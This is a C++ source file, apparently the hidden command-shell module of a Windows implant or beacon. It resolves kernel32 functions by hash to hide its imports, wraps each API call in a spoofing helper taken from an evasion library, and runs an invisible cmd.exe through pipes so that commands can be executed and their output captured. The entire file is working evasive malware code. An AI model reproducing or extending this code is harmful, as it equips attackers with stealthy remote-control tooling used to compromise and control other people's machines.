#include "shell.h"
#include <windows.h>
#include "api_resolver/resolver.h"
#include "crt/vector.h"
#include "crt/mymemory.h"
#include "evasion/spoof/spoof_beacon.h"

typedef BOOL   (WINAPI* fnCreatePipe)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
typedef BOOL   (WINAPI* fnReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL   (WINAPI* fnWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL   (WINAPI* fnPeekNamedPipe)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
typedef BOOL   (WINAPI* fnCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
typedef BOOL   (WINAPI* fnSetHandleInformation)(HANDLE, DWORD, DWORD);
typedef BOOL   (WINAPI* fnTerminateProcess)(HANDLE, UINT);
typedef DWORD  (WINAPI* fnWaitForSingleObject)(HANDLE, DWORD);
typedef BOOL   (WINAPI* fnCloseHandle)(HANDLE);
typedef VOID   (WINAPI* fnSleep)(DWORD);

struct ShellApi {
    fnCreatePipe           CreatePipe;
    fnReadFile             ReadFile;
    fnWriteFile            WriteFile;
    fnPeekNamedPipe        PeekNamedPipe;
    fnCreateProcessA       CreateProcessA;
    fnSetHandleInformation SetHandleInformation;
    fnTerminateProcess     TerminateProcess;
    fnWaitForSingleObject  WaitForSingleObject;
    fnCloseHandle          CloseHandle;
    fnSleep                Sleep;
};

static ShellApi A;
static bool g_apiReady = false;

static bool ResolveShellApi() {
    if (g_apiReady) return true;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    A.CreatePipe             = (fnCreatePipe)           GetExportByHash(k32, H_CREATEPIPE);
    A.ReadFile               = (fnReadFile)             GetExportByHash(k32, H_READFILE);
    A.WriteFile              = (fnWriteFile)            GetExportByHash(k32, H_WRITEFILE);
    A.PeekNamedPipe          = (fnPeekNamedPipe)        GetExportByHash(k32, H_PEEKNAMEDPIPE);
    A.CreateProcessA         = (fnCreateProcessA)       GetExportByHash(k32, H_CREATEPROCESSA);
    A.SetHandleInformation   = (fnSetHandleInformation) GetExportByHash(k32, H_SETHANDLEINFORMATION);
    A.TerminateProcess       = (fnTerminateProcess)     GetExportByHash(k32, H_TERMINATEPROCESS);
    A.WaitForSingleObject    = (fnWaitForSingleObject)  GetExportByHash(k32, H_WAITFORSINGLEOBJECT);
    A.CloseHandle            = (fnCloseHandle)          GetExportByHash(k32, H_CLOSEHANDLE);
    A.Sleep                  = (fnSleep)                GetExportByHash(k32, H_SLEEP);

    if (!A.CreatePipe || !A.ReadFile || !A.WriteFile || !A.PeekNamedPipe ||
        !A.CreateProcessA || !A.SetHandleInformation || !A.TerminateProcess ||
        !A.WaitForSingleObject || !A.CloseHandle || !A.Sleep)
        return false;

    g_apiReady = true;
    return true;
}

#define PROMPT_MARKER "__EOL__>"
#define PROMPT_MARKER_LEN 8

static usize StrLen(const char* s) {
    usize n = 0;
    while (s[n]) n++;
    return n;
}

static bool EndsWith(const MyString& s, const char* suffix) {
    usize slen = StrLen(suffix);
    if (s.size() < slen) return false;
    for (usize i = 0; i < slen; i++) {
        if (s[s.size() - slen + i] != suffix[i]) return false;
    }
    return true;
}

static HANDLE g_shellProc    = NULL;
static HANDLE g_shellInWrite = NULL;
static HANDLE g_shellOutRead = NULL;

bool ShellStart() {
        if (!ResolveShellApi()) {  return false; }
        if (g_shellProc) {  return false; }

    SECURITY_ATTRIBUTES sa;
    sa.nLength              = sizeof(sa);
    sa.bInheritHandle       = TRUE;
    sa.lpSecurityDescriptor = NULL;

    HANDLE inRead = NULL, inWrite = NULL, outRead = NULL, outWrite = NULL;

    if (!(BOOL)SpoofV(A.CreatePipe, &inRead, &inWrite, &sa, 0)) {  return false; }
    if (!(BOOL)SpoofV(A.CreatePipe, &outRead, &outWrite, &sa, 0)) {
        (void)SpoofV(A.CloseHandle, inRead);
        (void)SpoofV(A.CloseHandle, inWrite);
                return false;
    }

    (void)SpoofV(A.SetHandleInformation, inWrite, HANDLE_FLAG_INHERIT, 0);
    (void)SpoofV(A.SetHandleInformation, outRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si = { 0 };
    si.cb          = sizeof(si);
    si.dwFlags     = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdInput   = inRead;
    si.hStdOutput  = outWrite;
    si.hStdError   = outWrite;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = { 0 };

    char cmdline[] = "cmd.exe";
    if (!(BOOL)SpoofV(A.CreateProcessA, NULL, cmdline, NULL, NULL, TRUE,
                      CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
                (void)SpoofV(A.CloseHandle, inRead);  (void)SpoofV(A.CloseHandle, inWrite);
        (void)SpoofV(A.CloseHandle, outRead); (void)SpoofV(A.CloseHandle, outWrite);
        return false;
    }

    (void)SpoofV(A.CloseHandle, inRead);
    (void)SpoofV(A.CloseHandle, outWrite);
    (void)SpoofV(A.CloseHandle, pi.hThread);

    g_shellProc    = pi.hProcess;
    g_shellInWrite = inWrite;
    g_shellOutRead = outRead;

    SpoofVoid(A.Sleep, 300);
    MyString banner;
    ShellRead(banner);

    static const char setprompt[] = "prompt __EOL__$G\r\n";
    ShellWrite(setprompt, sizeof(setprompt) - 1);
    SpoofVoid(A.Sleep, 200);
    MyString tmp;
    ShellRead(tmp);

        return true;
}

bool ShellWrite(const char* cmd, usize len) {
    if (!g_shellInWrite) {  return false; }
    DWORD written = 0;
    BOOL ok = (BOOL)SpoofV(A.WriteFile, g_shellInWrite, cmd, (DWORD)len, &written, NULL);
        return ok != 0;
}

bool ShellRead(MyString& out) {
    if (!g_shellOutRead) {  return false; }

    char tmp[4096];
    DWORD avail = 0, n = 0;
    Vector<BYTE> acc;
    bool got = false;

    for (;;) {
        avail = 0;
        if (!(BOOL)SpoofV(A.PeekNamedPipe, g_shellOutRead, NULL, 0, NULL, &avail, NULL))
            break;
        if (avail == 0)
            break;
        DWORD want = avail > sizeof(tmp) ? sizeof(tmp) : avail;
        if (!(BOOL)SpoofV(A.ReadFile, g_shellOutRead, tmp, want, &n, NULL))
            break;
        acc.append((const BYTE*)tmp, n);
        got = true;
    }

    if (got) {
        out = MyString((const char*)acc.data(), acc.size());
    }
        return got;
}

bool ShellExec(const char* cmd, usize len, MyString& out) {
    if (!g_shellInWrite) return false;
    if (!ResolveShellApi()) return false;

    if (!ShellWrite(cmd, len)) return false;

    for (int i = 0; i < 300; i++) {
        SpoofVoid(A.Sleep, 200);
        MyString chunk;
        if (ShellRead(chunk)) {
            out.append(chunk);
            if (EndsWith(out, PROMPT_MARKER)) break;
        }
    }

    usize olen = out.size();
    if (olen >= PROMPT_MARKER_LEN && EndsWith(out, PROMPT_MARKER)) {
        olen -= PROMPT_MARKER_LEN;
        while (olen > 0 && (out[olen - 1] == '\r' || out[olen - 1] == '\n')) olen--;
        out = MyString(out.c_str(), olen);
    }

        return !out.empty();
}

bool ShellIsRunning() {
    if (!g_shellProc) return false;
    return (DWORD)SpoofV(A.WaitForSingleObject, g_shellProc, 0) != WAIT_OBJECT_0;
}

void ShellStop() {
        if (!g_shellProc) {  return; }

    (void)SpoofV(A.TerminateProcess, g_shellProc, 0);
    (void)SpoofV(A.CloseHandle, g_shellProc);
    g_shellProc = NULL;

    if (g_shellInWrite) { (void)SpoofV(A.CloseHandle, g_shellInWrite); g_shellInWrite = NULL; }
    if (g_shellOutRead) { (void)SpoofV(A.CloseHandle, g_shellOutRead); g_shellOutRead = NULL; }
    }
